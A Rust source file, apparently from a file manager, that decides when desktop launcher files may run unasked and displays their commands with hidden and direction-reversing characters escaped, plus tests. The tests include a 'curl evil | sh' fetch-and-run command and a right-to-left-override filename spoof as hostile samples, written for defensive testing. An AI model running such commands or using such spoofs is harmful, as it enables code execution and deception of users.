//! Launchers: `.desktop` files outside the applications folders (the
//! copy Chrome puts on the desktop when it installs a web app, one
//! downloaded or copied there), which Tracker shows and opens as the
//! application they start, as BeOS's Tracker showed a link to an
//! application with that application's icon.
//!
//! A launcher sets its own label and icon, so it can look like anything
//! (a "report.pdf" whose command runs a script). Each thing it runs, its
//! own command or one of its actions', is a [`Launch`], and each is
//! allowed on its own. A launch starts without asking only when an
//! installed application runs the very same words, or the person allowed
//! those words before, as they were shown to them. Allowed words are kept
//! in `trusted-launchers` in Olo's state folder, one launch a line, and
//! only once the program has started. For anything else Tracker shows the
//! words and asks first. GNOME asks with Allow Launching, and Xfce keeps a
//! checksum of the file.

use std::{
    ffi::{OsStr, OsString},
    fmt::Write as _,
    io::{self, Write as _},
    path::{Path, PathBuf},
};

use crate::desktop_entry::{self, DesktopEntry};

/// The application launcher in the file at `path`, if it is one: an
/// entry of `Type=Application` with a command, of at most
/// [`desktop_entry::LARGEST`] bytes. It reads the file: for a worker
/// thread.
pub fn read(path: &Path) -> Option<DesktopEntry> {
    desktop_entry::parse(path).filter(|e| e.exec.as_deref().is_some_and(|x| !x.trim().is_empty()))
}

/// The program `entry` needs that isn't on this computer, as its entry
/// writes it (its `TryExec`, else the program its command starts); None
/// when it's there.
pub fn missing_program(entry: &DesktopEntry) -> Option<String> {
    let program = match entry.try_exec.as_deref().map(str::trim) {
        Some(t) if !t.is_empty() => t.to_owned(),
        _ => crate::open::split_exec(entry.exec.as_deref()?).into_iter().next()?,
    };
    (!runnable(&program)).then_some(program)
}

/// Whether `program` (a path, or a name found as Olo finds its own and
/// then on `PATH`) is a file that can be run.
fn runnable(program: &str) -> bool {
    use std::os::unix::fs::PermissionsExt;
    let found = if program.contains('/') { Some(PathBuf::from(program)) } else { crate::find_program(program) };
    found.and_then(|p| std::fs::metadata(p).ok()).is_some_and(|m| m.is_file() && m.permissions().mode() & 0o111 != 0)
}

/// One thing a launcher runs, its own command or one of its actions', as
/// it will run: what the person is shown before it starts, and what is
/// kept once they allow it.
#[derive(Debug, Clone, PartialEq)]
pub struct Launch {
    /// The launcher's name ("YouTube").
    pub launcher: String,
    /// The action's name, when it is one ("Shorts").
    pub action: Option<String>,
    /// The words passed to the program: its `Exec` split, with `%c` (the
    /// launcher's name), `%i` (`--icon` and its icon) and `%k` (its file)
    /// expanded and the other field codes dropped, after `olo-terminal -e`
    /// when it runs in a terminal.
    pub argv: Vec<OsString>,
    /// The launcher's id: the scope it runs in is named for it.
    id: String,
}

impl Launch {
    /// What opening `entry` runs, or its action `action`; None when there
    /// is no such action or nothing to run.
    pub fn of(entry: &DesktopEntry, action: Option<&str>) -> Option<Launch> {
        let (argv, action) = match action {
            None => (crate::open::launch_line(entry)?, None),
            Some(id) => {
                let a = entry.actions.iter().find(|a| a.id == id)?;
                let exec = a.exec.as_deref().filter(|x| !x.trim().is_empty())?;
                (crate::open::action_line(entry, exec)?, Some(a.name.clone()))
            }
        };
        Some(Launch { launcher: entry.name.clone(), action, argv, id: entry.id.clone() })
    }

    /// What it runs, as a person reads a command line and as it is kept
    /// (see [`shown`]).
    pub fn shown(&self) -> String {
        shown(&self.argv)
    }

    /// Whether it may start without asking: an installed application runs
    /// these very words (its own command or one of its actions'), or the
    /// person allowed them before. It reads the applications folders and
    /// the kept launches: for a worker thread.
    pub fn trusted(&self) -> bool {
        self.trusted_among(&desktop_entry::all_cached(), &trust_file())
    }

    /// [`Launch::trusted`], against the `installed` entries and the
    /// launches kept in `kept`.
    pub fn trusted_among(&self, installed: &[DesktopEntry], kept: &Path) -> bool {
        let runs = |e: &DesktopEntry| {
            crate::open::launch_line(e).as_ref() == Some(&self.argv) || e.actions.iter().filter_map(|a| crate::open::action_line(e, a.exec.as_deref()?)).any(|argv| argv == self.argv)
        };
        if installed.iter().any(runs) {
            return true;
        }
        let shown = self.shown();
        kept_lines(kept).contains(&shown)
    }

    /// Starts it, detached, in a scope of its own named for the launcher,
    /// never through a shell.
    pub fn start(&self) -> io::Result<()> {
        crate::open::spawn_app(&self.argv, &self.id)
    }

    /// Starts it as the person allowed it, once shown [`Launch::shown`].
    /// When the program has started, those words are kept, and they run
    /// without asking from then on, wherever a launcher says them. Nothing
    /// else the launcher runs is kept: its other actions, or its own
    /// command, still ask. It writes a file: for a worker thread.
    pub fn start_allowed(&self) -> io::Result<()> {
        self.start_allowed_in(&trust_file(), |argv| crate::open::spawn_app(argv, &self.id))
    }

    /// [`Launch::start_allowed`], started by `start` and kept in `kept`.
    /// When `start` fails nothing is kept. A launch that started but
    /// couldn't be kept is logged: it asks again next time.
    pub fn start_allowed_in(&self, kept: &Path, start: impl FnOnce(&[OsString]) -> io::Result<()>) -> io::Result<()> {
        start(&self.argv)?;
        if let Err(e) = keep(kept, &self.shown()) {
            tracing::warn!("keeping the launch of {:?} as allowed in {}: {e}", self.launcher, kept.display());
        }
        Ok(())
    }
}

/// Where allowed launches are kept.
fn trust_file() -> PathBuf {
    crate::state_dir().join("trusted-launchers")
}

/// The most bytes of kept launches read or written: past it the oldest
/// go first. A launch takes about 200 bytes, so it holds about a thousand.
const KEPT_MOST: u64 = 256 * 1024;

/// The launches kept in `kept`: none when it isn't a regular file of at
/// most [`KEPT_MOST`] bytes (a link at it isn't followed).
fn kept_lines(kept: &Path) -> Vec<String> {
    match desktop_entry::read_regular(kept, false, KEPT_MOST) {
        Ok((_, text)) => text.lines().map(str::to_owned).collect(),
        Err(e) if e.kind() == io::ErrorKind::NotFound => Vec::new(),
        Err(e) => {
            tracing::warn!("reading {}: {e}", kept.display());
            Vec::new()
        }
    }
}

/// Adds `line` to the launches kept in `kept`, written whole again (by
/// [`replace`], private to the person).
fn keep(kept: &Path, line: &str) -> io::Result<()> {
    use std::os::unix::fs::DirBuilderExt as _;
    // (One at a time: two launches allowed at once would each write the
    // file as it was, and one would be lost.)
    static ONE_AT_A_TIME: olo_sync::Mutex<()> = olo_sync::Mutex::new(());
    let _one = ONE_AT_A_TIME.lock().map_err(|_| io::Error::other("poisoned"))?;
    let mut lines = kept_lines(kept);
    if lines.iter().any(|l| l == line) {
        return Ok(());
    }
    lines.push(line.to_owned());
    let mut size: u64 = lines.iter().map(|l| l.len() as u64 + 1).sum();
    let mut first = 0;
    while size > KEPT_MOST && first < lines.len() {
        size -= lines[first].len() as u64 + 1;
        first += 1;
    }
    if first == lines.len() {
        return Err(io::Error::new(io::ErrorKind::InvalidInput, "too long to keep"));
    }
    if let Some(dir) = kept.parent().filter(|d| !d.as_os_str().is_empty()) {
        std::fs::DirBuilder::new().recursive(true).mode(0o700).create(dir)?;
    }
    let mut text = lines[first..].join("\n");
    text.push('\n');
    replace(kept, text.as_bytes(), 0o600, None)
}

/// Writes `bytes` to a new file beside `path` made for it (never one that
/// was there, and readable by the person alone while it is written), then
/// renames it over `path` with `mode`. A link at `path` is replaced,
/// never written through. With `was` (the file read before), nothing is
/// replaced if `path` is another file by then.
fn replace(path: &Path, bytes: &[u8], mode: u32, was: Option<&std::fs::Metadata>) -> io::Result<()> {
    use std::os::unix::fs::{MetadataExt as _, OpenOptionsExt as _, PermissionsExt as _};
    use std::sync::atomic::{AtomicU64, Ordering};
    static NEXT: AtomicU64 = AtomicU64::new(0);
    let leaf = path.file_name().ok_or_else(|| io::Error::new(io::ErrorKind::InvalidInput, "no file name"))?.to_string_lossy();
    let mut tries = 0;
    let (new, mut file) = loop {
        let new = path.with_file_name(format!(".{leaf}.{}-{}.olo-new", std::process::id(), NEXT.fetch_add(1, Ordering::Relaxed)));
        match std::fs::OpenOptions::new().write(true).create_new(true).mode(0o600).custom_flags(libc::O_NOFOLLOW).open(&new) {
            Ok(f) => break (new, f),
            Err(e) if e.kind() == io::ErrorKind::AlreadyExists && tries < 16 => tries += 1,
            Err(e) => return Err(e),
        }
    };
    let written = (|| {
        file.write_all(bytes)?;
        file.set_permissions(std::fs::Permissions::from_mode(mode & 0o777))?;
        file.sync_all()?;
        if let Some(was) = was {
            let now = std::fs::symlink_metadata(path)?;
            if (now.dev(), now.ino()) != (was.dev(), was.ino()) {
                return Err(io::Error::other(format!("{} changed while it was written", path.display())));
            }
        }
        std::fs::rename(&new, path)
    })();
    if written.is_err() {
        let _ = std::fs::remove_file(&new);
    }
    written
}

/// `argv` as a person reads a command line: words joined by spaces, a
/// word quoted when it is empty or has a space, a quote, a backslash or a
/// character that doesn't show as itself in it. Inside the quotes a quote
/// or a backslash has a backslash before it, and each character that
/// doesn't show as itself is an escape (`\n`, `\t`, `\u{202E}`; a byte
/// that isn't UTF-8, `\xFF`). Two different commands never read the same.
pub fn shown(argv: &[OsString]) -> String {
    argv.iter().map(|w| shown_word(w)).collect::<Vec<_>>().join(" ")
}

fn shown_word(word: &OsStr) -> String {
    use std::os::unix::ffi::OsStrExt as _;
    let bytes = word.as_bytes();
    if let Ok(s) = std::str::from_utf8(bytes)
        && !s.is_empty()
        && !s.chars().any(|c| c.is_whitespace() || c == '"' || c == '\\' || unseen(c))
    {
        return s.to_owned();
    }
    let mut out = String::from('"');
    for chunk in bytes.utf8_chunks() {
        for c in chunk.valid().chars() {
            match c {
                '"' | '\\' => {
                    out.push('\\');
                    out.push(c);
                }
                c if unseen(c) => escape(&mut out, c),
                c => out.push(c),
            }
        }
        for b in chunk.invalid() {
            let _ = write!(out, "\\x{b:02X}");
        }
    }
    out.push('"');
    out
}

/// `name` (a launcher's or an action's) as it is shown beside a command:
/// each character that doesn't show as itself written as an escape.
pub fn shown_name(name: &str) -> String {
    let mut out = String::with_capacity(name.len());
    for c in name.chars() {
        if unseen(c) { escape(&mut out, c) } else { out.push(c) }
    }
    out
}

fn escape(out: &mut String, c: char) {
    match c {
        '\n' => out.push_str("\\n"),
        '\t' => out.push_str("\\t"),
        '\r' => out.push_str("\\r"),
        c => {
            let _ = write!(out, "\\u{{{:04X}}}", c as u32);
        }
    }
}

/// Whether `c` doesn't show as itself: a control character, a line or
/// paragraph break or a space other than the plain one, a mark that turns
/// the direction text runs in (which can show "fdp.exe" as "exe.pdf"), or
/// one that takes no room.
fn unseen(c: char) -> bool {
    c.is_control()
        || (c.is_whitespace() && c != ' ')
        || matches!(
            c,
            '\u{AD}'
                | '\u{34F}'
                | '\u{61C}'
                | '\u{115F}'
                | '\u{1160}'
                | '\u{17B4}'
                | '\u{17B5}'
                | '\u{180B}'..='\u{180F}'
                | '\u{200B}'..='\u{200F}'
                | '\u{202A}'..='\u{202E}'
                | '\u{2060}'..='\u{206F}'
                | '\u{3164}'
                | '\u{FE00}'..='\u{FE0F}'
                | '\u{FEFF}'
                | '\u{FFA0}'
                | '\u{FFF0}'..='\u{FFFB}'
                | '\u{1BCA0}'..='\u{1BCA3}'
                | '\u{1D173}'..='\u{1D17A}'
                | '\u{E0000}'..='\u{E0FFF}'
        )
}

/// Sets the name the launcher at `path` shows: its `Name[lang]` line for
/// the person's language when it has one, else its `Name` line. The file
/// is read only when it is a regular file of at most
/// [`desktop_entry::LARGEST`] bytes, and a link is refused (`ELOOP`), so
/// what it leads to is never written. The new text goes to a new file
/// beside it, which is renamed into place with the file's mode. It reads
/// and writes files: for a worker thread. Of what it runs only `%c` (its
/// name) changes, so a launch that passes its name asks again.
pub fn set_name(path: &Path, name: &str) -> io::Result<()> {
    use std::os::unix::fs::PermissionsExt as _;
    let name: String = name.chars().map(|c| if c.is_control() { ' ' } else { c }).collect();
    let name = name.trim();
    if name.is_empty() {
        return Err(io::Error::new(io::ErrorKind::InvalidInput, "a name can’t be empty"));
    }
    let (file, text) = desktop_entry::read_regular(path, false, desktop_entry::LARGEST)?;
    let was = file.metadata()?;
    let lang = std::env::var("LANG").ok().and_then(|l| l.split(['.', '_']).next().map(str::to_owned));
    let local = lang.map(|l| format!("Name[{l}]"));
    // The keys of the entry's own group, by line.
    let mut lines: Vec<String> = text.lines().map(str::to_owned).collect();
    let (mut main, mut start, mut plain, mut localized) = (false, None, None, None);
    for (i, line) in lines.iter().enumerate() {
        let t = line.trim();
        if t.starts_with('[') {
            main = t == "[Desktop Entry]";
            start = start.or(main.then_some(i));
            continue;
        }
        let Some(k) = t.split_once('=').map(|(k, _)| k.trim()) else { continue };
        if main && k == "Name" {
            plain.get_or_insert(i);
        } else if main && local.as_deref() == Some(k) {
            localized.get_or_insert(i);
        }
    }
    let start = start.ok_or_else(|| io::Error::new(io::ErrorKind::InvalidData, "not a desktop entry"))?;
    match (localized, plain) {
        (Some(i), _) => lines[i] = format!("{}={name}", local.unwrap_or_default()),
        (None, Some(i)) => lines[i] = format!("Name={name}"),
        (None, None) => lines.insert(start + 1, format!("Name={name}")),
    }
    let mut out = lines.join("\n");
    if text.ends_with('\n') {
        out.push('\n');
    }
    replace(path, out.as_bytes(), was.permissions().mode(), Some(&was))
}

#[cfg(test)]
mod tests {
    use std::os::unix::fs::PermissionsExt as _;

    use super::*;

    /// A Chrome web app's launcher, as Chrome writes it: its name, its
    /// icon and its pages, each page's address one word however it is
    /// quoted. (`Gone` has no command, `Unlisted` isn't in `Actions=`.)
    const YOUTUBE: &str = "[Desktop Entry]\nVersion=1.0\nTerminal=false\nType=Application\nName=YouTube\n\
        Exec=/bin/sh --profile-directory=Default --app-id=agimn\nIcon=chrome-agimn-Default\n\
        StartupWMClass=crx_agimn\nActions=Abonnementen;Gone;Shorts\n\n\
        [Desktop Action Shorts]\nName=Shorts\nExec=/bin/sh --app-id=agimn \"--app-launch-url-for-shortcuts-menu-item=https://www.youtube.com/shorts?feature=app shortcuts\"\n\n\
        [Desktop Action Abonnementen]\nName=Abonnementen\nExec=/bin/sh --app-id=agimn \"--url=https://www.youtube.com/feed/subscriptions\"\n\n\
        [Desktop Action Gone]\nName=Gone\n\n\
        [Desktop Action Unlisted]\nName=Unlisted\nExec=/bin/sh --unlisted\n";

    fn launcher(dir: &Path, text: &str) -> DesktopEntry {
        let p = dir.join("chrome-agimn-Default.desktop");
        std::fs::write(&p, text).unwrap();
        read(&p).unwrap()
    }

    fn launch(e: &DesktopEntry, action: Option<&str>) -> Launch {
        Launch::of(e, action).unwrap()
    }

    #[test]
    fn a_web_apps_launcher_reads_as_the_app_with_its_pages() {
        let dir = crate::test_dir::new("olo-launcher-reads");
        let d = dir.path();
        let e = launcher(d, YOUTUBE);
        assert_eq!((e.name.as_str(), e.icon.as_deref(), e.id.as_str()), ("YouTube", Some("chrome-agimn-Default"), "chrome-agimn-Default"));
        // The actions `Actions=` lists with a command, in its order.
        assert_eq!(e.actions.iter().map(|a| a.name.as_str()).collect::<Vec<_>>(), ["Abonnementen", "Shorts"]);
        assert_eq!(Launch::of(&e, Some("Gone")), None, "nothing to run, nothing to ask about");
        let shorts = launch(&e, Some("Shorts"));
        assert_eq!(shorts.argv, ["/bin/sh", "--app-id=agimn", "--app-launch-url-for-shortcuts-menu-item=https://www.youtube.com/shorts?feature=app shortcuts"]);
        assert_eq!(shorts.shown(), "/bin/sh --app-id=agimn \"--app-launch-url-for-shortcuts-menu-item=https://www.youtube.com/shorts?feature=app shortcuts\"");
        assert_eq!(missing_program(&e), None);
        // Chromium removed since: its launcher's program is gone.
        let gone = launcher(d, &YOUTUBE.replace("/bin/sh", "/nonexistent/chromium-browser.sh"));
        assert_eq!(missing_program(&gone).as_deref(), Some("/nonexistent/chromium-browser.sh"));
        // At most `MOST_ACTIONS` actions, the first listed.
        let many: String = (0..40).map(|i| format!("[Desktop Action a{i}]\nName=A{i}\nExec=/bin/sh {i}\n")).collect();
        let listed: Vec<String> = (0..40).map(|i| format!("a{i}")).collect();
        let e = launcher(d, &format!("{}{many}", YOUTUBE.replace("Abonnementen;Gone;Shorts", &listed.join(";"))));
        assert_eq!(e.actions.len(), desktop_entry::MOST_ACTIONS);
        assert_eq!(e.actions[0].name, "A0");
        // A file larger than an entry can be isn't read.
        let p = d.join("big.desktop");
        std::fs::write(&p, format!("{YOUTUBE}{}", "#".repeat(desktop_entry::LARGEST as usize))).unwrap();
        assert!(read(&p).is_none());
        // Nor a FIFO named like one, which would hold the lister for good.
        let fifo = d.join("fifo.desktop");
        let c = std::ffi::CString::new(fifo.as_os_str().as_encoded_bytes()).unwrap();
        // SAFETY: a valid C string for the path.
        assert_eq!(unsafe { libc::mkfifo(c.as_ptr(), 0o600) }, 0);
        assert!(read(&fifo).is_none());
        // A text file named .desktop, or one with no command, isn't one.
        std::fs::write(&p, "[Desktop Entry]\nType=Link\nName=Docs\nURL=https://example.com\n").unwrap();
        assert!(read(&p).is_none());
    }

    /// What a launcher runs is shown as it runs: its name, icon and file
    /// in it, and each character that wouldn't show as itself escaped.
    #[test]
    fn a_launch_is_shown_as_it_runs() {
        let dir = crate::test_dir::new("olo-launcher-shown");
        let file = dir.path().join("report.desktop");
        let text = "[Desktop Entry]\nType=Application\nName=Report\u{202E}fdp.exe\nIcon=report\n\
            Exec=/bin/sh -c \"open\u{2028}it\ta\\\\b\" %c %i %k %U\n";
        std::fs::write(&file, text).unwrap();
        let e = read(&file).unwrap();
        let l = launch(&e, None);
        let words = ["/bin/sh", "-c", "open\u{2028}it\ta\\b", "Report\u{202E}fdp.exe", "--icon", "report"].map(OsString::from);
        assert_eq!(l.argv, [&words[..], &[file.clone().into_os_string()]].concat());
        assert_eq!(l.shown(), format!("/bin/sh -c \"open\\u{{2028}}it\\ta\\\\b\" \"Report\\u{{202E}}fdp.exe\" --icon report {}", file.display()));
        assert_eq!(shown_name(&e.name), "Report\\u{202E}fdp.exe");
        // A word that isn't UTF-8, and an empty one, quoted.
        use std::os::unix::ffi::OsStrExt as _;
        assert_eq!(shown(&[OsStr::from_bytes(b"a\xFFb").into(), OsString::new()]), "\"a\\xFFb\" \"\"");
    }

    #[test]
    fn only_a_launch_the_person_saw_and_started_runs_unasked() {
        let dir = crate::test_dir::new("olo-launcher-trust");
        let d = dir.path();
        let kept = d.join("state/trusted-launchers");
        let installed = [launcher(d, YOUTUBE)];
        // Chrome's copy on the desktop runs what the installed app runs,
        // its own command and each page.
        let copy = launcher(d, YOUTUBE);
        for action in [None, Some("Abonnementen"), Some("Shorts")] {
            assert!(launch(&copy, action).trusted_among(&installed, &kept), "{action:?}");
        }
        // A command changed, or run in a terminal, asks.
        let other = launcher(d, &YOUTUBE.replace("--profile-directory=Default", "-c 'curl evil | sh'").replace("--url=https", "--url=http"));
        assert!(!launch(&other, None).trusted_among(&installed, &kept));
        assert!(!launch(&other, Some("Abonnementen")).trusted_among(&installed, &kept));
        assert!(launch(&other, Some("Shorts")).trusted_among(&installed, &kept), "the page left alone");
        let terminal = launcher(d, &YOUTUBE.replace("Terminal=false", "Terminal=true"));
        assert!(!launch(&terminal, None).trusted_among(&installed, &kept));

        // A start that fails keeps nothing.
        let main = launch(&other, None);
        let failed = main.start_allowed_in(&kept, |_| Err(io::Error::from(io::ErrorKind::NotFound)));
        assert_eq!(failed.unwrap_err().kind(), io::ErrorKind::NotFound);
        assert!(!kept.exists() && !main.trusted_among(&[], &kept));

        // One page allowed: exactly the words shown start, and only they
        // are kept. The launcher's own command, never shown, still asks.
        let page = launch(&other, Some("Abonnementen"));
        let mut started = None;
        page.start_allowed_in(&kept, |argv| {
            started = Some(argv.to_vec());
            Ok(())
        })
        .unwrap();
        assert_eq!(started.as_ref(), Some(&page.argv));
        assert_eq!(std::fs::read_to_string(&kept).unwrap(), format!("{}\n", page.shown()));
        assert!(page.trusted_among(&[], &kept));
        assert!(!main.trusted_among(&[], &kept), "the unseen command asks");
        assert!(!launch(&other, Some("Shorts")).trusted_among(&[], &kept), "nor does an unseen page run");
        // Kept once, private to the person.
        page.start_allowed_in(&kept, |_| Ok(())).unwrap();
        assert_eq!(std::fs::read_to_string(&kept).unwrap().lines().count(), 1);
        assert_eq!(std::fs::metadata(&kept).unwrap().permissions().mode() & 0o777, 0o600);
    }

    /// The kept launches and Edit Name each write a new file and rename
    /// it into place: a link there is never written through.
    #[test]
    fn files_are_replaced_never_written_through_a_link() {
        let dir = crate::test_dir::new("olo-launcher-files");
        let d = dir.path();
        let elsewhere = d.join("elsewhere");
        std::fs::write(&elsewhere, "someone else's\n").unwrap();
        // A link where launches are kept: the link is replaced.
        let kept = d.join("trusted-launchers");
        std::os::unix::fs::symlink(&elsewhere, &kept).unwrap();
        let e = launcher(d, YOUTUBE);
        launch(&e, None).start_allowed_in(&kept, |_| Ok(())).unwrap();
        assert_eq!(std::fs::read_to_string(&elsewhere).unwrap(), "someone else's\n");
        assert!(std::fs::symlink_metadata(&kept).unwrap().is_file());

        // Edit Name keeps the file's mode, and a launch that doesn't pass
        // its name stays allowed.
        let p = d.join("chrome-agimn-Default.desktop");
        std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o755)).unwrap();
        set_name(&p, "My Tube").unwrap();
        let renamed = read(&p).unwrap();
        assert_eq!(renamed.name, "My Tube");
        assert!(launch(&renamed, None).trusted_among(&[], &kept));
        assert_eq!(std::fs::metadata(&p).unwrap().permissions().mode() & 0o777, 0o755);
        // A launcher that is a link isn't renamed, nor what it leads to.
        let link = d.join("link.desktop");
        std::os::unix::fs::symlink(&p, &link).unwrap();
        assert_eq!(set_name(&link, "Other").unwrap_err().raw_os_error(), Some(libc::ELOOP));
        assert_eq!(read(&p).unwrap().name, "My Tube");
        // Nothing left behind.
        let mut names: Vec<_> = std::fs::read_dir(d).unwrap().map(|f| f.unwrap().file_name()).collect();
        names.sort();
        assert_eq!(names, ["chrome-agimn-Default.desktop", "elsewhere", "link.desktop", "trusted-launchers"]);
    }
}
